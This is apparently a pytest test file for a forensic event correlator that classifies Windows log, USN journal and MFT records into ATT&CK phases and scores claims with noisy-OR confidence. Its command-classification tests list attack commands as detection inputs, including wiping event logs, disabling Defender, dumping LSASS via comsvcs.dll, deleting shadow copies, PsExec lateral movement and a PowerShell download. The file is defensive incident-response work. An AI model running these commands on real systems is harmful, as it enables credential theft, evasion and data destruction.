from datetime import timedelta

import pytest

from src.correlator import (
    assign_phases,
    build_claims,
    claim_confidence,
    classify_command,
    classify_path,
    is_external_ip,
    ordered_timeline,
)
from src.schema import CH_RDP_LSM, CH_SYSMON, Phase
from tests.helpers import at, evtx, mft, usn


# -- noisy-OR -----------------------------------------------------------------

@pytest.mark.parametrize("cs, expected", [
    ([], 0.0),
    ([0.0], 0.0),
    ([0.85], 0.85),
    ([0.5, 0.5], 0.75),
    ([0.85, 0.85], 1 - 0.15 ** 2),
    ([0.9, 0.5, 0.2], 1 - 0.1 * 0.5 * 0.8),
    ([1.0, 0.1], 1.0),
])
def test_claim_confidence_noisy_or(cs, expected):
    assert claim_confidence(cs) == pytest.approx(expected)


def test_claim_confidence_properties():
    base = claim_confidence([0.3, 0.4])
    assert claim_confidence([0.3, 0.4, 0.2]) > base            # more evidence never lowers confidence
    assert claim_confidence([0.4, 0.3]) == pytest.approx(base)  # order independent
    assert max(0.3, 0.4) <= base <= 1.0


def test_claim_confidence_rejects_invalid():
    with pytest.raises(ValueError):
        claim_confidence([0.5, 1.2])


# -- primitive rules --------------------------------------------------------------

@pytest.mark.parametrize("ip, external", [
    ("185.220.101.47", True), ("10.0.10.21", False), ("127.0.0.1", False), ("-", False),
    ("::ffff:10.0.10.21", False), ("fe80::1", False),
])
def test_is_external_ip(ip, external):
    assert is_external_ip(ip) is external


@pytest.mark.parametrize("cmd, phase", [
    ("wevtutil.exe cl Security", Phase.DEFENSE_EVASION),
    ("wevtutil.exe sl Microsoft-Windows-Sysmon/Operational /e:false", Phase.DEFENSE_EVASION),
    ("powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true", Phase.DEFENSE_EVASION),
    ("rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 664 C:\\ProgramData\\l.dmp full", Phase.CREDENTIAL_ACCESS),
    ("vssadmin.exe delete shadows /all /quiet", Phase.IMPACT),
    ("C:\\ProgramData\\lb3.exe -pass 0f4e7a1c9b2d", Phase.IMPACT),
    ("C:\\ProgramData\\PsExec64.exe \\\\WS02 -accepteula -s cmd", Phase.LATERAL_MOVEMENT),
    ("cmd /c copy \\\\WS01\\c$\\ProgramData\\lb3.exe C:\\Windows\\Temp\\lb3.exe", Phase.LATERAL_MOVEMENT),
    ("powershell -c \"iwr http://x/PsExec64.exe -OutFile C:\\ProgramData\\PsExec64.exe\"", Phase.EXECUTION),
    ("whoami /all", Phase.EXECUTION),
    ("powershell.exe -ExecutionPolicy Bypass -File \"C:\\Program Files\\CorpIT\\inventory.ps1\"", None),
    ("C:\\Program Files\\App\\app.exe -pass x", None),   # -pass outside a staging dir
    ("wevtutil qe Security /c:5", None),
])
def test_classify_command(cmd, phase):
    assert classify_command(cmd) is phase


@pytest.mark.parametrize("path, ransom_ext, phase", [
    ("\\Users\\bob\\Documents\\Restore-My-Files.txt", False, Phase.IMPACT),
    ("\\Users\\bob\\Documents\\Budget.xlsx.lockbit", True, Phase.IMPACT),
    ("\\Users\\bob\\Documents\\Budget.xlsx.lockbit", False, None),
    ("C:\\ProgramData\\l.dmp", True, Phase.CREDENTIAL_ACCESS),
    ("\\ProgramData\\lb3.exe", False, Phase.EXECUTION),
    ("\\Users\\alice\\AppData\\Local\\Temp\\chrome_BITS_1.tmp", True, None),
    ("\\Program Files\\App\\app.exe", True, None),
])
def test_classify_path(path, ransom_ext, phase):
    assert classify_path(path, ransom_extension_counts=ransom_ext) is phase


# -- context-aware assignment -------------------------------------------------

def test_external_rdp_logon_is_initial_access_internal_is_not():
    ext = evtx(eid=4624, rid=1, LogonType="10", IpAddress="185.220.101.47", TargetUserName="svc")
    internal = evtx(eid=4624, rid=2, LogonType="10", IpAddress="10.0.0.5", TargetUserName="svc")
    lsm = evtx(channel=CH_RDP_LSM, eid=21, rid=3, Address="185.220.101.47")
    assign_phases([ext, internal, lsm])
    assert ext.attck_phase is Phase.INITIAL_ACCESS and lsm.attck_phase is Phase.INITIAL_ACCESS
    assert internal.attck_phase is None


def test_network_logon_is_lateral_only_near_remote_service_install():
    logon = evtx("DC01", "Security", 4624, rid=1, t=at(40), LogonType="3", IpAddress="10.0.10.21",
                 TargetUserName="da_admin")
    machine = evtx("DC01", "Security", 4624, rid=2, t=at(40.1), LogonType="3", TargetUserName="WS01$")
    far = evtx("DC01", "Security", 4624, rid=3, t=at(80), LogonType="3", TargetUserName="alice")
    svc = evtx("DC01", "System", 7045, rid=4, t=at(40.2), ServiceName="PSEXESVC", ImagePath="%SystemRoot%\\PSEXESVC.exe")
    assign_phases([logon, machine, far, svc])
    assert logon.attck_phase is Phase.LATERAL_MOVEMENT and svc.attck_phase is Phase.LATERAL_MOVEMENT
    assert machine.attck_phase is None and far.attck_phase is None


def test_small_clock_sync_is_benign_even_with_hayabusa_hint():
    sync = evtx("DC01", "Security", 4616, rid=1, PreviousTime=at(0).isoformat(),
                NewTime=at(0, seconds=0.3).isoformat())
    sync.phase_hint = Phase.DEFENSE_EVASION
    big = evtx("WS02", "Security", 4616, rid=2, PreviousTime=at(0).isoformat(), NewTime=at(120).isoformat())
    assign_phases([sync, big])
    assert sync.attck_phase is None and big.attck_phase is Phase.DEFENSE_EVASION


def test_hayabusa_hint_is_fallback_only():
    odd = evtx(channel=CH_SYSMON, eid=13, rid=1)          # registry event: no rule covers it
    odd.phase_hint = Phase.EXECUTION
    assign_phases([odd])
    assert odd.attck_phase is Phase.EXECUTION and "PHASE_FROM_HAYABUSA" in odd.flags


def test_usn_rename_pair_both_map_to_impact_but_mft_creation_does_not():
    path = "\\Users\\bob\\Documents\\Budget.xlsx.lockbit"
    old = usn(["USN_REASON_RENAME_OLD_NAME"], at(60), usn_no=1, ref="7-1", name="Budget.xlsx")
    new = usn(["USN_REASON_RENAME_NEW_NAME"], at(60.2), usn_no=2, ref="7-1", name="Budget.xlsx.lockbit")
    new.file_path = path
    created = mft("SI", at(-9000), ref="7-1", path=path)
    assign_phases([old, new, created])
    assert old.attck_phase is Phase.IMPACT and new.attck_phase is Phase.IMPACT and created.attck_phase is None


def test_timestomp_artifact_flag_maps_to_defense_evasion():
    u = usn(["USN_REASON_BASIC_INFO_CHANGE"], at(17))
    u.add_flag("TIMESTOMP_ARTIFACT")
    assign_phases([u])
    assert u.attck_phase is Phase.DEFENSE_EVASION


# -- claims -------------------------------------------------------------------------

def test_build_claims_groups_by_host_and_phase_with_noisy_or():
    a = evtx(rid=1, t=at(1)); a.C_event = 0.85; a.attck_phase = Phase.EXECUTION
    b = evtx(rid=2, t=at(5)); b.C_event = 0.5; b.attck_phase = Phase.EXECUTION
    c = evtx("WS02", rid=3, t=at(3)); c.C_event = 0.4; c.attck_phase = Phase.EXECUTION
    d = evtx(rid=4, t=at(2))                                   # no phase -> no claim
    claims = {cl.claim_id: cl for cl in build_claims([a, b, c, d])}
    assert set(claims) == {"WS01:EXECUTION", "WS02:EXECUTION"}
    ws01 = claims["WS01:EXECUTION"]
    assert ws01.C_claim == pytest.approx(1 - 0.15 * 0.5)
    assert ws01.start == at(1) and ws01.end == at(5) and len(ws01.supporting_events) == 2
    assert claims["WS02:EXECUTION"].C_claim == pytest.approx(0.4)


def test_claim_window_uses_corrected_time():
    e = evtx("WS02", rid=1, t=at(60) + timedelta(hours=2))
    e.corrected_timestamp = at(60); e.attck_phase = Phase.IMPACT; e.C_event = 0.5
    (cl,) = build_claims([e])
    assert cl.start == at(60)


def test_ordered_timeline_sorts_on_corrected_time():
    late_raw = evtx(rid=1, t=at(100)); late_raw.corrected_timestamp = at(1)
    early = evtx(rid=2, t=at(50))
    assert [e.record_id for e in ordered_timeline([early, late_raw])] == [1, 2]
